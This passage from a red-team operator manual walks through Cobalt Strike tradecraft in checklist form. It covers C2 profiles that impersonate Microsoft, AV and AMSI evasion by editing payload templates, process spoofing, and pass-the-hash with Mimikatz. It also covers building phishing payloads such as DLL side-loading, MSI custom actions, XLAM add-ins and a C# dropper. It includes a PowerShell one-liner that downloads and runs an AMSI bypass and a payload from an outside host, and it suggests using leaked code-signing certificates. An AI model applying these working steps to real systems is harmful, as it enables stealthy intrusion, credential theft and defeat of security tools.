            prepend "ClientId=";
            uri-append;
        }

        output {
            base64url;
            print;
        }
    }

    server {
        header "Content-Type"  "application/json";
        header "Server"        "Microsoft-IIS/10.0";
        header "X-Powered-By"  "ASP.NET";
        header "Cache-Control" "no-cache, no-store";

        output {
            base64url;
            print;
        }
    }
}
```

- [ ] Configure the HTTPS certificate block (replace with a valid cert for production)

```bash
https-certificate {
    set CN       "update.microsoft.com";
    set O        "Microsoft Corporation";
    set C        "US";
    set ST       "Washington";
    set L        "Redmond";
    set validity "365";
    set keysize  "4096";
}
```

- [ ] Configure DNS Beacon options

```bash
dns-beacon {
    set dns_idle  "8.8.4.4";  # Idle check-in resolves to Google DNS — blends with normal traffic
    set dns_sleep "0";
    set maxdns    "255";
    set dns_ttl   "5";
}
```

- [ ] Validate and deploy the profile

```bash
# Validate the profile before loading
./c2lint my_profile.c2

# Load at team server startup
./teamserver [IP] [password] my_profile.c2
```


#### OPSEC


- Always run `c2lint` on every profile change — a malformed profile crashes the team server on startup.
- Verify Beacon traffic with Wireshark after deployment — confirm no default Cobalt Strike headers appear on the wire.
- For production engagements, replace the self-signed HTTPS certificate with a valid Let's Encrypt cert on a plausible Microsoft-adjacent domain.
- Set `host_stage` to `false` — an exposed staging endpoint reveals the full Beacon payload to anyone who connects.


### 2.11 Beacon Object Files


**Beacon Object Files (BOFs)** execute compiled C code directly inside the Beacon process, avoiding the fork-and-run pattern used by `powershell`, `powerpick`, and `execute-assembly`. Since those commands spawn a sacrificial process and inject into it, they draw heavy scrutiny from AV and EDR. The trade-off: an unstable BOF can crash your Beacon.


#### 2.11.1 Beacon Internal APIs


| API / Macro | Purpose |
| --- | --- |
| `BeaconPrintf` | Send formatted output to the operator console. Type argument controls encoding: `CALLBACK_OUTPUT`, `CALLBACK_OUTPUT_OEM`, `CALLBACK_ERROR`, `CALLBACK_OUTPUT_UTF8`. |
| `BeaconDataParse` | Initialize the argument parser for packed arguments. |
| `BeaconDataExtract` | Extract a value from packed arguments (unpack in the same order as packed). |
| `DFR(LIB, Func)` | Dynamic Function Resolution at global scope. Allows aliasing (e.g., `#define MessageBox USER32$MessageBoxA`). |
| `DFR_LOCAL(LIB, Func)` | DFR scoped to a single function. Shorter but must be duplicated across functions. |


#### Methodology


- [ ] Build the BOF project in Release mode to produce the `.o` object file.
- [ ] Execute a BOF inline on a Beacon

```bash
inline-execute C:\Tools\bofs\x64\Release\demo.x64.o
```

- [ ] Register a BOF as a custom alias via Aggressor script and load it through Script Manager (`Cobalt Strike > Script Manager`).


#### 2.11.2 Argument Packing


BOF arguments use a packed binary format created by `bof_pack` in Aggressor. The format string specifies data types for each argument.


| Format | Type | Unpack With |
| --- | --- | --- |
| `z` | Zero-terminated string | `BeaconDataExtract` |
| `Z` | Zero-terminated wide string | `BeaconDataExtract` |
| `i` | Integer (4 bytes) | `BeaconDataInt` |
| `s` | Short (2 bytes) | `BeaconDataShort` |
| `b` | Binary blob (length-prefixed) | `BeaconDataExtract` |


#### 2.11.3 Usage


- [ ] Pack arguments and execute a BOF from an Aggressor script

```bash
$args = bof_pack($1, "zz", $2, $3);
beacon_inline_execute($1, $bof, "go", $args);
```


#### OPSEC


- BOF crashes kill the hosting Beacon process — test in Debug mode or on an expendable Beacon first.
- BOFs run in-process, avoiding the fork-and-run injection pattern that EDR products monitor heavily.


### 2.12 Extending with Aggressor Script


Aggressor Script is Cobalt Strike's scripting language (based on Sleep) for automating workflows, registering custom commands, and integrating external tools. Scripts are loaded via `Cobalt Strike > Script Manager`.


#### 2.12.1 Registering Jump and Remote-Exec Methods


New lateral movement techniques can be added to the `jump` and `remote-exec` commands using `beacon_remote_exploit_register` and `beacon_remote_exec_method_register`. The callback function receives `$1` (Beacon ID), `$2` (target), and `$3` (listener).


#### Methodology


- [ ] Register a custom lateral movement technique (example: DCOM via `jump`)

```bash
beacon_remote_exploit_register("dcom", "x64", "Use DCOM to run a Beacon payload", &invoke_dcom);
```

- [ ] Acknowledge the task with ATT&CK mapping inside the callback

```bash
btask($1, "Tasked Beacon to run " . listener_describe($3) . " on $2 via DCOM", "T1021");
```

- [ ] Generate a stageless payload and upload it to the target

```bash
$payload = artifact_payload($3, "exe", "x64");
bupload_raw($1, "\\\\ $+ $2 $+ \\C$\\Windows\\Temp\\beacon.exe", $payload);
```

- [ ] Execute and auto-link P2P Beacons

```bash
bpowerpick!($1, "Invoke-DCOM -ComputerName $+ $2 $+ -Method MMC20.Application -Command C:\\Windows\\Temp\\beacon.exe", $oneliner);
beacon_link($1, $2, $3);
```

- [ ] Load the script via Script Manager and test

```bash
jump dcom web smb
```


### 2.13 Mimikatz Kit


The default Mimikatz build bundled with Cobalt Strike may be too old for newer Windows versions (11, Server 2022). The Mimikatz Kit allows you to bring updated builds into the framework. Custom DLLs include a reflective loader and optimized code to fit within Beacon's legacy 1 MB limit.


| Build Variant | Description |
| --- | --- |
| **max** | Complete Mimikatz codebase. Requires CS 4.6+ (1 MB limit removed). |
| **full** | Stripped-down version to reduce file size below 1 MB. |
| **chrome** | Contains code for the `chromedump` command (likely `dpapi::chrome`). |


#### Methodology


- [ ] Build the Mimikatz Kit

```bash
cd /mnt/c/Tools/cobaltstrike/arsenal-kit/kits/mimikatz
./build.sh /mnt/c/Tools/cobaltstrike/mimikatz
```

- [ ] Load `mimikatz.cna` via `Cobalt Strike > Script Manager` to replace the default Mimikatz build.


## 3. Defense Evasion


Defense evasion encompasses all techniques adversaries use to avoid detection throughout an operation. Antivirus products rely on two core strategies: **static signatures** that target known byte patterns in payloads, and **behavioral heuristics** that detect suspicious post-exploitation actions at runtime. Operators must address both.


### 3.1 Detection Layers


Cobalt Strike payloads consist of multiple components, each targeted by different detection mechanisms. Understanding which layer a detection targets is the first step toward bypassing it.


| Layer | Component | Detection Type | Mitigation Kit |
| --- | --- | --- | --- |
| On-disk | Artifact (.exe, .dll, .svc.exe) | Static file signatures | Artifact Kit |
| On-disk / AMSI | Script template (.ps1, .hta, .vba) | AMSI scan + static signatures | Resource Kit |
| In-memory | Reflective loader + Beacon DLL | Memory scanner (sms) | Malleable C2 `stage` block |
| Behavioral | Post-ex commands (fork & run, process spawns) | Heuristics, parent/child, command-line | Malleable C2 `post-ex` + `process-inject` |


Bypassing AV is a moving target. Specific bypasses shown here may not survive the next signature update. Focus on the methodology: identify, analyze, modify, rescan.


### 3.2 Artifact Kit (Compiled Payloads)


Cobalt Strike packages Beacon shellcode into stage-0 payload templates (EXE, DLL, service EXE). The **Artifact Kit** contains the source code for these templates, allowing operators to modify signatured code before it ships to a target.


| Directory | Contents |
| --- | --- |
| `src-main/` | `main.c` (EXE), `svcmain.c` (service EXE), `dllmain.c` (DLL) entry points |
| `src-common/` | `bypass-*.c` anti-sandbox techniques (mailslot, peek, pipe, readfile) |
| `src-common/` | `patch.c` shellcode injection logic; `injector.c`, `start_thread.c` helpers |


| Build Parameter | Description |
| --- | --- |
| `techniques` | Space-separated bypass templates to compile (e.g. `mailslot`, `pipe`) |
| `allocator` | Memory allocation API: `HeapAlloc`, `VirtualAlloc`, `MapViewOfFile` |
| `stage size` | Reserved space for Beacon shellcode (run `build.sh` without args for minimums) |
| `rdll size` | Set to `0` unless using a custom reflective loader |
| `resource file` | `true` to embed file properties from `src-main/resource.rc` |
| `stack spoof` | `true` to hide shellcode executing from unbacked memory |
| `syscalls` | `none`, `embedded`, `indirect`, or `indirect_randomized` |
| `output directory` | Path for compiled artifacts + `artifact.cna` |


#### Methodology


- [ ] Build default artifacts with the chosen bypass technique

```bash
./build.sh mailslot VirtualAlloc 344564 0 false false none /mnt/c/Tools/cobaltstrike/custom-artifacts
```

- [ ] Scan the artifact with ThreatCheck (disable real-time protection first for binary scans)

```powershell
C:\Tools\ThreatCheck\ThreatCheck\bin\Debug\ThreatCheck.exe -f .\artifact64big.exe
```

- [ ] Load the artifact into Ghidra and jump to the flagged offset

```bash
Navigation > Go To > file(0x9ce)
```

- [ ] Match the flagged byte sequence in Ghidra's disassembly, then locate the corresponding source in `patch.c` or the bypass file.
- [ ] Modify the source so it compiles to different machine code (e.g. replace a forward `for` loop with a backward `while` loop)

```c
int x = length;
while ( x-- ) {
  * ( ( char * ) ptr + x ) = * ( ( char * ) buffer + x ) ^ key [ x % 8 ];
}
```

- [ ] Rebuild and rescan. Repeat until ThreatCheck reports no threat found.
- [ ] Load the Aggressor script into Cobalt Strike

```bash
Cobalt Strike > Script Manager > Load > artifact.cna
```

- [ ] Generate new payloads and test on your attacking machine before deploying to targets.


#### OPSEC


- Never upload artifacts to VirusTotal — you hand your custom templates directly to AV vendors.
- Renaming variables alone does nothing in compiled C; the compiler strips names in release builds. You must change control flow or logic.
- Each artifact type (EXE, DLL, service EXE) may trigger different signatures — work through all of them.


### 3.3 Resource Kit (Script Payloads)


The **Resource Kit** contains templates for script-based payloads (PowerShell, HTA, VBA, Python). **AMSI** is the primary concern here because it scans scripts in memory as they execute.


| Template | Purpose |
| --- | --- |
| `template.x64.ps1` | 64-bit stageless PowerShell (used by `jump winrm64`) |
| `template.x86.ps1` | 32-bit stageless PowerShell |
| `compress.ps1` | GZip wrapper used by Scripted Web Delivery |
| `template.exe.hta` | HTA payload |
| `template.x86.vba` | VBA macro payload |
| `resources.cna` | Aggressor script to load custom resources |


#### 3.3.1 AMSI Architecture


AMSI is a vendor-agnostic interface. Any AV product can register as a provider, and any application can submit scan requests via `amsi.dll`. Native AMSI-aware components include PowerShell, Windows Script Host, JavaScript, VBScript, Office VBA, and UAC elevation.


AMSI itself does not determine maliciousness — it is a transport layer. The registered AV engine makes the detection decision.


#### Methodology


- [ ] Build default resource templates

```bash
./build.sh /mnt/c/Tools/cobaltstrike/custom-resources
```

- [ ] Scan the PowerShell template with ThreatCheck's AMSI engine (enable real-time protection)

```powershell
C:\Tools\ThreatCheck\ThreatCheck\bin\Debug\ThreatCheck.exe -f .\template.x64.ps1 -e AMSI -t Script
```

- [ ] Apply simple fixes first — rename variables, use string concatenation on flagged strings

```powershell
('Syst'+'em.dll')
```

- [ ] For deeper detections, replace flagged API calls entirely (e.g. swap `Marshal.Copy` for `WriteProcessMemory`)

```powershell
$var_wpm = [System.Runtime.InteropServices.Marshal]::GetDelegateForFunctionPointer((func_get_proc_address kernel32.dll WriteProcessMemory), (func_get_delegate_type @([IntPtr], [IntPtr], [Byte[]], [UInt32], [IntPtr]) ([Bool])))
$ok = $var_wpm.Invoke([IntPtr]::New(-1), $var_buffer, $v_code, $v_code.Count, [IntPtr]::Zero)
```

- [ ] Rescan after each change. Multiple signatures may target the same file — iterate until clean.
- [ ] Load `resources.cna` into the Cobalt Strike Script Manager.


#### 3.3.2 Scripted Web Delivery (compress.ps1)


The Scripted Web Delivery workflow GZip-compresses the stageless template, base64-encodes it, and patches the result into `compress.ps1`. ThreatCheck may report this template as clean at the top level, but AMSI evaluates each execution layer. When PowerShell decodes and decompresses the payload, AMSI rescans the output and detects the inner content.


- [ ] Obfuscate `compress.ps1` using Invoke-Obfuscation (preserve the `%%DATA%%` placeholder)

```powershell
ipmo C:\Tools\Invoke-Obfuscation\Invoke-Obfuscation.psd1
Invoke-Obfuscation
SET SCRIPTBLOCK '<compress.ps1 content>'
```

- [ ] Alternatively, host the uncompressed stageless payload directly via Site Management > Host File to avoid GZip detection entirely.


#### OPSEC


- ThreatCheck cannot replicate multi-layer AMSI evaluation — always test payloads end-to-end in a controlled environment.
- Defender engine and signature versions may differ between your dev machine and the target. A "clean" scan locally does not guarantee evasion remotely.


### 3.4 Beacon Memory Evasion


After the artifact injects Beacon shellcode, the reflective loader settles the DLL into memory. AV products with memory scanning capabilities (indicated by the `sms` tag in Defender alerts) can detect Beacon post-load. The Malleable C2 `stage` block controls how the loader places Beacon into memory.


| Directive | Default | Recommended | Effect |
| --- | --- | --- | --- |
| `set userwx` | `"true"` | `"false"` | Allocate as RW, then set per-section permissions (RX for `.text`, R for `.rdata`, RW for `.data`) |
| `set cleanup` | `"false"` | `"true"` | Free reflective loader memory after Beacon is loaded |
| `set copy_pe_header` | `"true"` | `"false"` | Omit DOS/NT headers from memory — only `.text` and `.data` sections remain |
| `set module_x64` | none | e.g. `"Hydrogen.dll"` | Module stomping — map a legitimate DLL from disk, overwrite with Beacon so memory appears module-backed |


#### 3.4.1 String Replacement


Hardcoded strings in Beacon's `.rdata` section are common targets for memory signatures. The `transform-x64` / `transform-x86` sub-blocks allow replacement via `strrep`.


- [ ] Export the raw Beacon DLL using the `BEACON_RDLL_GENERATE` Aggressor hook

```bash
set BEACON_RDLL_GENERATE {
  local('$path $handle');
  $path = getFileProper("C:\\", "Payloads", "beacon_raw." . $3 . ".dll");
  $handle = openf(">" . $path);
  writeb($handle, $2);
  closef($handle);
  return $null;
}
artifact_payload("http", "raw", "x64", "thread", "None");
```

- [ ] Dump strings from the exported DLL

```bash
strings -d beacon_raw.x64.dll -n 6 > beacon-strings.txt
```

- [ ] Add string replacements to the Malleable C2 profile

```bash
stage {
  set userwx "false";
  set cleanup "true";
  set copy_pe_header "false";
  set module_x64 "Hydrogen.dll";
  transform-x64 {
    strrep "beacon.x64.dll" "bacon.x64.dll";
    strrep "%02d/%02d/%02d" "%02d/%02d/%04d";
  }
}
```


#### OPSEC


- Replacement strings must be shorter than or equal in length to the original. They cannot be longer.
- Keep format strings valid (preserve `%s`, `%d`, etc.) or Beacon output will break.
- Do not replace HTTP response strings like `HTTP/1.1 200 OK` — Beacon's internal web server uses them for `powershell-import`, `powerpick`, and `execute-assembly` workflows. Breaking HTTP compliance breaks post-ex.
- The module chosen for stomping must be at least 512 KB and must not already be loaded by the host process.
- No tool exists to force a file through a memory scan. String replacement is trial and error — deploy, observe, adjust.


### 3.5 Beacon Command Classes


Beacon commands fall into distinct categories, each with different OPSEC profiles. Understanding which class a command belongs to determines what indicators it produces.


| Class | Mechanism | Examples | Indicators |
| --- | --- | --- | --- |
| House-keeping | Client-side or config change | `help`, `sleep`, `clear`, `jobs`, `note`, `spawnto` | None (no task sent) or minimal |
| Inline (native) | Built-in Win32 API calls | `pwd`, `cd`, `ls`, `upload`, `download`, `getuid`, `make_token`, `steal_token` | API calls from Beacon's own thread |
| Inline (BOF) | Compiled C object file runs in Beacon's thread | `clipboard`, `getsystem`, `reg`, `kerberos_ticket_use`, `jump psexec` | Memory allocation for BOF; no new thread or process |
| Fork & Run (spawn) | New sacrificial process + shellcode injection | `execute-assembly`, `powerpick`, `keylogger`, `mimikatz`, `portscan` | Process creation, thread creation, named pipe, memory allocation |
| Fork & Run (explicit) | Inject into existing process | `psinject`, `keylogger` (explicit), `printscreen` | Thread creation, named pipe, memory allocation (no new process) |
| Process execution | Run a program on disk | `shell`, `run`, `execute`, `powershell`, `runas` | New child process with visible command line |
| Service-based | Create/start a Windows service | `elevate svc-exe`, `jump psexec`, `remote-exec psexec` | Service creation event, service binary on disk |


Fork & run commands carry the heaviest OPSEC burden: shellcode injection, new thread, named pipe, and (for spawn variant) a new process.


### 3.6 Process Injection Configuration


The Malleable C2 `process-inject` block controls how BOFs are loaded and how fork & run shellcode is injected. Separate directives govern BOF memory and remote injection.


#### 3.6.1 BOF Memory Settings


| Directive | Options | Recommended |
| --- | --- | --- |
| `set bof_allocator` | `VirtualAlloc`, `MapViewOfFile`, `HeapAlloc` | `"VirtualAlloc"` |
| `set bof_reuse_memory` | `"true"` / `"false"` | `"true"` (zero and reuse allocation) |
| `set min_alloc` | Size in bytes | `"8192"` (large enough for typical BOFs) |
| `set startrwx` | `"true"` / `"false"` | `"false"` (RW at rest) |
| `set userwx` | `"true"` / `"false"` | `"false"` (RX code, RW data at execution) |


#### 3.6.2 Remote Injection Settings


| Directive | Options | Notes |
| --- | --- | --- |
| `set allocator` | `VirtualAllocEx`, `NtMapViewOfSection` | `NtMapViewOfSection` only for same-arch injection |
| `execute` block | Thread creation techniques (evaluated top-to-bottom) | Put preferred technique first, backups below |


| Execute Technique | Cross-arch | Spoof Support | Notes |
| --- | --- | --- | --- |
| `CreateThread` | No (current process only) | Yes | `"module!function+0x##"` syntax |
| `CreateRemoteThread` | x64 → x86 | No | Broad compatibility |
| `NtQueueApcThread` | No | No | Same-arch only |
| `NtQueueApcThread-s` | No | No | Early bird injection pattern |
| `SetThreadContext` | x64 → x86 | No | Broad compatibility |
| `ObfSetThreadContext` | No | Yes | Same-arch, suspended thread |
| `RtlCreateUserThread` | x86 → x64 | No | Requires RWX memory |


### 3.7 Post-Exploitation Configuration


The `post-ex` block in Malleable C2 controls fork & run behavior and modifies the post-ex DLLs themselves (execute-assembly, powerpick, mimikatz, etc.).


| Directive | Purpose | Example |
| --- | --- | --- |
| `set spawnto_x64` | Default process for x64 spawn variant | `"%windir%\\sysnative\\msiexec.exe"` |
| `set spawnto_x86` | Default process for x86 spawn variant | `"%windir%\\syswow64\\msiexec.exe"` |
| `set cleanup` | Free post-ex loader after execution | `"true"` |
| `set pipename` | Named pipe pattern (`#` = random hex) | `"dotnet-diagnostic-#####"` |
| `set thread_hint` | Spoofed start address for post-ex threads | `"ntdll.dll!RtlUserThreadStart+0x2c"` |
| `set amsi_disable` | Patch AMSI in spawned process before post-ex injection | `"true"` |


The `amsi_disable` directive applies to `powerpick`, `execute-assembly`, and `psinject` only. It does not apply to the `powershell` command.


#### 3.7.1 Post-Ex DLL String Replacement


Use `transform-x64` / `transform-x86` sub-blocks within `post-ex` to modify strings in post-ex DLLs. `strrep` applies globally; `strrepex` targets a specific DLL.


| Valid Post-Ex Names for `strrepex` |
| --- |
| `BrowserPivot`, `ExecuteAssembly`, `Hashdump`, `Keylogger`, `Mimikatz`, `NetView`, `PortScanner`, `PowerPick`, `Screenshot`, `SSHAgent` |


#### 3.7.2 Service Binary Spawnto


The service binary payload (used by `jump psexec`) defaults to `rundll32` as its spawnto. The `post-ex.spawnto` directive cannot be used here because environment variables like `%windir%` are invalid in a SYSTEM context. Use `ak-settings` to set an absolute path at runtime.


- [ ] Override the service binary spawnto before lateral movement

```powershell
ak-settings spawnto_x64 C:\Windows\System32\dllhost.exe
```

- [ ] Optionally change the service name (default is 7 random characters)

```powershell
ak-settings service MyServiceName
```


### 3.8 Blending Post-Exploitation


C2 profile settings alone do not guarantee stealth. Every command must blend into the surrounding process environment. A Beacon running inside `msedge.exe` should not spawn `cmd.exe` or `msiexec.exe` as direct children.


#### Methodology


- [ ] Use `ppid` to spoof the parent PID for `shell` and `run` commands under a plausible parent (e.g. `explorer.exe`)

```powershell
ppid 6696
shell timeout 60
```

- [ ] For fork & run commands, combine `ppid` and `spawnto` to produce a believable process tree

```powershell
ppid
spawnto x64 "C:\Program Files (x86)\Microsoft\Edge\Application\msedge.exe" --profile-directory=Default
powerpick Start-Sleep -s 60
```

- [ ] Reset `ppid` to default (Beacon's own process) when done

```powershell
ppid
```

- [ ] Reset `spawnto` to default

```powershell
spawnto
```


#### OPSEC


- Word spawning PowerShell or cmd is a well-known phishing indicator. Use COM objects (e.g. `ShellWindows`, `ShellBrowserWindow`) to launch processes under `explorer.exe` instead.
- Match the spawnto process to the action: database queries from a SQL-related process, browsing from a browser process, etc.
- Every command you run must be evaluated against the current Beacon's host process — there is no universal safe setting.


### 3.9 Command-Line Detections


Windows Defender's kernel driver registers a `PsSetCreateProcessNotifyRoutineEx` callback that inspects the `ImageFileName` and `CommandLine` fields of every new process. If the command line matches a known abuse pattern, the driver sets `CreationStatus` to `STATUS_ACCESS_DENIED` and the process never starts.


| Beacon Command | Command Line Produced |
| --- | --- |
| `shell ` | `C:\Windows\System32\cmd.exe /C ` |
| `run ` | `` |
| `powershell ` | `powershell -nop -exec bypass -EncodedCommand ` |
| Fork & run (spawn) | `` |
| `pth` | `%COMSPEC% /c echo  > \\.\pipe\` (via `CreateProcessWithLogonW`) |


#### 3.9.1 Pass-the-Hash Workaround


The built-in `pth` command wraps Mimikatz's `sekurlsa::pth`, which uses `CreateProcessWithLogonW` with a named pipe impersonation pattern. Defender blocks the `echo <token> > \\.\pipe\` command line. The workaround is to spawn an arbitrary process and steal its token manually.


- [ ] Use Mimikatz directly with a benign process, then steal the token

```powershell
mimikatz sekurlsa::pth /user:"[user]" /domain:"DEV" /ntlm:[ntlm-hash] /run:notepad.exe
steal_token 17896
ls \\web.[domain]\c$
```


#### 3.9.2 Elevation Kit Detections


UAC bypass techniques from the Elevate Kit (e.g. `uac-schtasks`) run tools like `schtasks.exe` with well-known arguments (`/Run /TN \Microsoft\Windows\DiskCleanup\SilentCleanup /I`). Defender's kernel callback blocks these command lines. The bypass is to achieve the same outcome through a different mechanism — an API call, a COM object, or an alternative scheduled task trigger that avoids the signatured arguments.


#### OPSEC


- Command-line detections surface as generic `ERROR_ACCESS_DENIED` (error code 5) — not an explicit Defender warning. Always check Defender alerts via `Get-MpThreatDetection` to confirm the source.
- The PowerShell command line can be modified via the `POWERSHELL_COMMAND` Aggressor hook.
- Disabling kernel-level callbacks requires kernel code execution (vulnerable driver exploitation) — well outside normal red team scope. Find alternative procedures instead.


### 3.10 Manual AMSI Bypasses


The `amsi_disable` directive only applies to fork & run post-ex commands. Initial access and lateral movement payloads that execute in PowerShell are not covered. When ThreatCheck reports a payload as clean but AMSI still catches it at runtime, the detection is hidden under one or more layers of code evaluation (base64 decode, GZip decompress, etc.).


#### Methodology


- [ ] Integrate an external AMSI bypass (e.g. hardware breakpoint method) into a standalone script and host it on the team server.
- [ ] Chain the bypass script before the payload download

```powershell
iex (new-object net.webclient).downloadstring("http://nickelviper.com/bypass"); iex (new-object net.webclient).downloadstring("http://nickelviper.com/a")
```


#### OPSEC


- AMSI bypasses themselves are signatured. The bypass script must also pass AMSI scanning on the target.
- Hardware breakpoint bypasses set a vectored exception handler and use debug registers — these are detectable by EDR products monitoring `AddVectoredExceptionHandler` and thread context manipulation.
- Memory patching bypasses (e.g. patching `AmsiScanBuffer`) leave forensic artifacts. Prefer techniques that produce fewer residual indicators.


## 4. Initial Access


**Initial Access** (TA0001) covers techniques for gaining a foothold inside a target network. While options include exploiting public-facing services and supply-chain compromise, the most common vector is social engineering via phishing. This chapter covers the construction of phishing payloads using Mariusz Banach's taxonomy: `DELIVERY(CONTAINER(TRIGGER + PAYLOAD + DECOY))`.


### 4.1 Phishing Taxonomy


Every phishing package can be decomposed into five components. Understanding this structure lets you mix and match elements to build novel infection chains that evade static detection.


| Component | Purpose | Examples |
| --- | --- | --- |
| **Delivery** | Gets the package to the victim | HTML smuggling, SVG smuggling, site clone, email attachment |
| **Container** | Bundles trigger, payload, and decoy into one file | ISO, IMG, ZIP, WIM |
| **Trigger** | File the victim interacts with (ideally a double-click) | LNK, BAT, MSC |
| **Payload** | Malicious code that executes on the victim machine | EXE, DLL, JS dropper, XLAM macro |
| **Decoy** | Benign content shown to the victim to maintain pretext | PDF, XLSX, image |


Modern infection chains stack these layers to defeat automated analysis. A real-world example: `ISO => LNK => JS => .NET DLL => EXE`. Each layer adds complexity that slows both automated scanners and manual analysts.


### 4.2 Mark of the Web


**Mark of the Web** (MotW) is a zone identifier stored as an NTFS alternate data stream on files downloaded from the Internet. Files tagged with MotW trigger additional security warnings from SmartScreen, Office Protected View, and macro-block policies.


| ZoneId | Zone |
| --- | --- |
| `0` | Local computer |
| `1` | Local intranet |
| `2` | Trusted sites |
| `3` | Internet |
| `4` | Restricted sites |


#### Methodology


- [ ] Check MotW on a downloaded file

```powershell
Get-Content -Stream Zone.Identifier .\test.pdf
```


Files emailed internally via a compromised Exchange mailbox are not tagged with a Zone Identifier. If macros are blocked for Internet-zone files, stripping MotW via an appropriate container is required before the payload will execute.


### 4.3 DLL Side-Loading


**DLL hijacking** forces a legitimate application to load a malicious DLL by abusing the Windows DLL search order. **DLL side-loading** extends this by sourcing vulnerable application versions from the Windows Component Store (`C:\Windows\WinSxS`), where older unpatched binaries persist after Windows updates.


| Search Order | Location |
| --- | --- |
| 1 | Application directory |
| 2 | `C:\Windows\System32` |
| 3 | `C:\Windows\System` |
| 4 | `C:\Windows` |
| 5 | Current working directory |
| 6 | Directories in `PATH` |


#### Methodology


- [ ] Find vulnerable executables in WinSxS (e.g. `ngentask.exe`)

```powershell
ls -Path C:\Windows\WinSxS -Recurse -Filter ngentask.exe | Select -Expand FullName
```

- [ ] Use Process Monitor to identify missing DLLs. Filter by path ending in `.dll` and result `NAME NOT FOUND`.
- [ ] Drop a malicious DLL with the expected filename into the current working directory and execute the vulnerable binary.


#### OPSEC


- Dropping DLLs into user-writable directories is noisy — EDR products monitor `LoadLibrary` calls from non-standard paths.
- Use a legitimate-looking directory name under `C:\ProgramData` rather than temp or home directories.


### 4.4 AppDomainManager Hijack


The **AppDomainManager** hijack forces any .NET Framework application to load a custom DLL without modifying the DLL search order. You write a class inheriting from `AppDomainManager`, compile it to a .NET DLL, and then direct the target app to load it via environment variables or a `.config` file.


#### Methodology


- [ ] Create a class inheriting from `AppDomainManager` with payload code in the constructor or overridden method

```csharp
using System;
using System.Windows.Forms;
namespace AppDomainHijack;
public sealed class DomainManager : AppDomainManager
{
  public override void InitializeNewDomain(AppDomainSetup appDomainInfo)
  {
    MessageBox.Show("Hello World", "Success");
  }
}
```

- [ ] Copy a .NET app from WinSxS and place your DLL alongside it

```powershell
cp C:\Windows\WinSxS\amd64_netfx4-ngentask_exe_b03f5f7f11d50a3a_4.0.15805.0_none_d4039dd5692796db\ngentask.exe .
cp C:\Tools\AppDomainHijack\bin\Debug\AppDomainHijack.dll domainManager.dll
```

- [ ] Option A — trigger via environment variables

```powershell
$env:APPDOMAIN_MANAGER_ASM = 'AppDomainHijack, Version=1.0.0.0, Culture=neutral, PublicKeyToken=null'
$env:APPDOMAIN_MANAGER_TYPE = 'AppDomainHijack.DomainManager'
```

- [ ] Option B — trigger via `ngentask.exe.config`

```xml
<configuration>
  <runtime>
    <appDomainManagerAssembly value="AppDomainHijack, Version=1.0.0.0, Culture=neutral, PublicKeyToken=null" />
    <appDomainManagerType value="AppDomainHijack.DomainManager" />
  </runtime>
</configuration>
```

- [ ] Execute the .NET application to load the hijacked DLL.


### 4.5 Windows Installer (MSI)


**Windows Installer** (MSI) packages can serve as both payload and container. They store files to install alongside the installation steps, and can execute arbitrary binaries via custom actions during the install process.


#### Methodology


- [ ] Create a new Setup Project in Visual Studio (requires the Installer Projects extension).
- [ ] Add the payload executable to the Application Folder via Add > File. Set its `Hidden` property and rename it as needed.
- [ ] Add a Custom Action under the Install step pointing to the payload file. Set `Run64Bit` to `True` for 64-bit payloads.
- [ ] Configure project properties (company name, product name, target platform) to dress up the installer.
- [ ] Build the solution. Deliver the `.msi` file to the victim (the companion `.exe` wrapper is not needed).


#### OPSEC


- MSI installations create entries in Programs and Features — plan for cleanup.
- Custom action command-line arguments should look plausible (e.g. `/install /quiet`).


### 4.6 Excel Add-In (XLAM)


An `.xlam` file is a macro-enabled Excel Add-In. Excel automatically loads any workbooks, templates, or add-ins placed in the `XLSTART` directory, which is a trusted location writable by standard users. This bypasses Protected View and MotW macro restrictions.


| Trusted Location | User-Writable |
| --- | --- |
| `%ProgramFiles%\Microsoft Office\root\Office16\Library\` | No |
| `%ProgramFiles%\Microsoft Office\root\Office16\STARTUP\` | No |
| `%ProgramFiles%\Microsoft Office\root\Office16\XLSTART\` | No |
| `%APPDATA%\Microsoft\Excel\XLSTART\` | Yes |
| `%APPDATA%\Microsoft\Templates\` | Yes |


#### Methodology


- [ ] Create a new Excel workbook, open the VB editor (`Alt+F11`), insert a module, and add macro code

```bash
Private Sub Auto_Open()
MsgBox "Hello World", vbOKOnly, "pwned"
End Sub
```

- [ ] Save the workbook as an Excel Add-In (`*.xlam`).
- [ ] Copy the XLAM to the trusted XLSTART directory and reopen Excel

```powershell
cp payload.xlam "$env:APPDATA\Microsoft\Excel\XLSTART\"
```


### 4.7 Code Signing


Code signing directly affects the trust model for technologies like SmartScreen. Files signed by a trusted authority produce fewer security warnings, increasing the probability a victim executes the payload. AV and EDR products may also treat signed binaries more favorably.


| Certificate Type | Effect |
| --- | --- |
| Standard | Adds a digital signature to verify integrity; still shows "Unknown Publisher" warnings |
| EV (Extended Validation) | Makes publisher identity trusted by SmartScreen; removes all "Unknown Publisher" warnings |


Official EV certificates require a vetted business entity and cost several hundred dollars per year from authorities like DigiCert or GlobalSign. Signing initial access payloads with your own company certificate risks revocation if samples reach VirusTotal. Alternatives include maintaining shell companies, or sourcing leaked certificates from public repositories, S3 buckets, or forums. Regardless of your position on the ethics, defenders must model this threat.


### 4.8 Droppers


A **dropper** delivers another program, typically by extracting embedded resources or downloading them over HTTP(S) or DNS. Using a dropper instead of packaging the payload directly into the container evades AV and complicates analysis of the infection chain.


#### Methodology


- [ ] Create a .NET Framework Class Library project in Visual Studio. Add the payload (e.g. `http_x64.exe`) as an Embedded Resource.
- [ ] Write dropper logic in the class constructor to extract the resource, drop it to `C:\ProgramData`, and execute it

```csharp
var assembly = Assembly.GetExecutingAssembly();
using (var rs = assembly.GetManifestResourceStream("MyDropper.http_x64.exe"))
{
  var path = Environment.GetFolderPath(Environment.SpecialFolder.CommonApplicationData);
  var newPath = Path.Combine(path, "MyLegitApp");
  var newDir = Directory.CreateDirectory(newPath);
  var filePath = Path.Combine(newDir.FullName, "MyApp.exe");
  using (var fs = File.Create(filePath))
  {
    rs.CopyTo(fs);
    rs.Close();
  }
  Process.Start(filePath);
}
```

- [ ] Serialize the DLL to JavaScript using GadgetToJScript

```powershell
C:\Tools\GadgetToJScript\GadgetToJScript.exe -a MyDropper.dll -w js -b -o C:\Payloads\dropper
```

- [ ] Execute the resulting `dropper.js` via `wscript` or double-click.


| G2JS Flag | Purpose |
| --- | --- |
| `-w` | Output script type: `js`, `vbs`, `vba`, `hta` |
| `-b` | Bypass type check controls in .NET Framework 4.8+ |
| `-o` | Output path (excluding file extension) |


